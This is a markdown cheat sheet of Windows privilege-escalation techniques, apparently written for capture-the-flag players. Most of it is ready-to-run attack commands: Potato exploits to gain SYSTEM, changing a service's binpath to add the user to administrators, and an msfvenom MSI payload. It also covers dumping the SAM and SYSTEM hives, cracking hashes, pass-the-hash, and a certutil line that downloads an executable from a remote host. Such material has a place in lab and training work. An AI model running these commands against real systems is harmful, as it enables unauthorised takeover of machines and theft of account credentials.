---
title: Windows command-line tricks and privilege escalation basics (whoami /priv, services, LOLBAS, SeImpersonate, stored creds)
category: misc
tags: [windows, privesc, privilege-escalation, lolbas, whoami-priv, seimpersonate, printspoofer, godpotato, juicypotato, potato, unquoted-service-path, weak-service-permissions, accesschk, sc, alwaysinstallelevated, scheduled-tasks, dll-hijacking, registry, autologon, cmdkey, runas, credential-manager, sam, system, secretsdump, mimikatz, winpeas, powerup, seatbelt, powershell, certutil, findstr, ads, alternate-data-streams, uac]
sources: [https://lolbas-project.github.io/, https://github.com/peass-ng/PEASS-ng, https://github.com/itm4n/PrintSpoofer, https://github.com/BeichenDream/GodPotato, https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation, https://github.com/swisskyrepo/PayloadsAllTheThings, https://github.com/zernanvash/cheatsheet, https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk]
---
# Windows CLI tricks and privilege escalation

## Flag hunting and Windows file tricks
**When you see:** RDP/WinRM/cmd access, "find the flag on this machine", hidden files, NTFS streams.
**Try:**
```cmd
dir /s /b C:\*flag* 2>nul
dir /a /s C:\Users                                 :: /a shows hidden and system files
findstr /si /m "flag{" C:\Users\*.txt C:\inetpub\*.config
dir /r                                             :: shows alternate data streams (file.txt:hidden.txt:$DATA)
more < file.txt:hidden.txt                         :: read an ADS
type C:\Users\*\Desktop\*.txt
attrib                                              :: H/S attributes
```
```powershell
Get-ChildItem -Path C:\ -Recurse -Force -ErrorAction SilentlyContinue -Include *flag*,*.kdbx,*.config
Get-Item .\file.txt -Stream * ; Get-Content .\file.txt -Stream hidden.txt
Get-History ; type (Get-PSReadlineOption).HistorySavePath       # PowerShell history often has passwords
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('ZmxhZw=='))
certutil -decode b64.txt out.bin ; certutil -encodehex f.bin out.hex
```
**Pitfalls:** PowerShell `-EncodedCommand` payloads are base64 of UTF-16LE (decode with `[Text.Encoding]::Unicode`).
**Sources:** https://lolbas-project.github.io/ , https://github.com/zernanvash/cheatsheet (Windows Privilege Escalation Cheat Sheet)

## Baseline enumeration and automated tools
**When you see:** a fresh low-privilege Windows shell.
**Try:**
```cmd
whoami /all          :: user, groups, privileges, integrity
systeminfo           :: OS build, hotfixes (feed to wesng)
net user & net localgroup administrators
ipconfig /all & netstat -ano
tasklist /svc
schtasks /query /fo LIST /v | findstr /i "TaskName Run"
reg query HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon   :: AutoAdminLogon / DefaultPassword
cmdkey /list         :: stored creds -> runas /savecred /user:admin cmd
```
Automated: `winPEASx64.exe`, `PowerUp.ps1` (`Invoke-AllChecks`), `Seatbelt.exe -group=all`, `PrivescCheck.ps1` (itm4n).
**Pitfalls:** Defender may delete tools; obfuscated builds or manual checks are fallback. Always check 32 vs 64-bit (`[Environment]::Is64BitProcess`).
**Sources:** https://github.com/peass-ng/PEASS-ng , https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation

## SeImpersonatePrivilege / SeAssignPrimaryToken (service accounts) -> SYSTEM via Potatoes
**When you see:** `whoami /priv` shows `SeImpersonatePrivilege Enabled` (IIS AppPool, MSSQL, network service shells).
**Try:**
```cmd
PrintSpoofer64.exe -i -c cmd                          :: Windows 10 / Server 2016-2019
GodPotato-NET4.exe -cmd "cmd /c whoami > C:\temp\w.txt"   :: broad support Server 2012-2022, Win 8-11
JuicyPotatoNG.exe -t * -p C:\windows\system32\cmd.exe -a "/c whoami > C:\temp\w.txt"
```
**Pitfalls:** pick the Potato by OS build; old JuicyPotato needs a valid CLSID and fails on Server 2019+.
**Sources:** https://github.com/itm4n/PrintSpoofer , https://github.com/BeichenDream/GodPotato

## Service misconfigurations: unquoted paths, weak permissions, writable binaries
**When you see:** service path `C:\Program Files\My App\svc.exe` without quotes; you can modify a service's config; service binary in a writable folder.
**Try:**
```cmd
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows\\" | findstr /i /v """
sc qc VulnSvc
accesschk.exe /accepteula -uwcqv %USERNAME% *          :: services you can modify (Sysinternals)
icacls "C:\Program Files\My App"
sc config VulnSvc binpath= "cmd /c net localgroup administrators %USERNAME% /add"
sc stop VulnSvc & sc start VulnSvc
```
Unquoted path: drop `C:\Program Files\My.exe` (first space-split candidate) if that folder is writable, then restart the service or reboot.
**Pitfalls:** need rights to restart the service (or wait for reboot); `wmic` is deprecated on newest builds (use `Get-CimInstance Win32_Service`).
**Sources:** https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk , https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation

## AlwaysInstallElevated, scheduled tasks, DLL hijacking, autoruns
**When you see:** both `HKLM` and `HKCU` `...\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated = 1`; a SYSTEM scheduled task running a script you can write; program loading a missing DLL from a writable directory.
**Try:**
```cmd
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msfvenom -p windows/x64/exec CMD="net localgroup administrators user /add" -f msi -o x.msi   :: build on attacker box
msiexec /quiet /qn /i x.msi
schtasks /query /fo LIST /v   ->  icacls C:\path\task.ps1
```
DLL hijack: find missing DLL loads with Process Monitor (filter Result = NAME NOT FOUND, Path ends with .dll) and place a DLL with the same name in the first searched writable dir.
**Pitfalls:** both registry keys must be 1 for AlwaysInstallElevated.
**Sources:** https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation , https://github.com/swisskyrepo/PayloadsAllTheThings

## Credentials on disk: SAM/SYSTEM, unattend files, browser/app configs, LOLBAS reads
**When you see:** backups `C:\Windows\Repair\SAM`, `C:\Windows\System32\config\RegBack`, `unattend.xml`, `sysprep.inf`, `web.config`, `.kdbx`, PuTTY/WinSCP sessions in registry.
**Try:**
```cmd
reg save HKLM\SAM sam.hive & reg save HKLM\SYSTEM system.hive      :: needs admin / SeBackupPrivilege
dir /s /b C:\unattend.xml C:\Windows\Panther\*.xml 2>nul
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s
reg query HKCU\Software\Martin Prikryl\WinSCP 2\Sessions /s
```
```bash
impacket-secretsdump -sam sam.hive -system system.hive LOCAL       # on attacker box -> NTLM hashes
hashcat -m 1000 nt.txt rockyou.txt ; evil-winrm -i IP -u Administrator -H <NTHASH>   # pass-the-hash
```
LOLBAS: signed Windows binaries that download/execute/read files (`certutil -urlcache -f http://x/a.exe a.exe`, `bitsadmin`, `esentutl /y /vss` to copy locked files, `robocopy /b` with SeBackupPrivilege).
**Pitfalls:** unattend passwords are often base64 of password+"Password" suffix. SeBackupPrivilege lets you copy SAM/SYSTEM even when not admin (`robocopy /b`, `diskshadow`).
**Sources:** https://lolbas-project.github.io/ , https://github.com/zernanvash/cheatsheet (Windows Privilege Escalation Cheat Sheet)
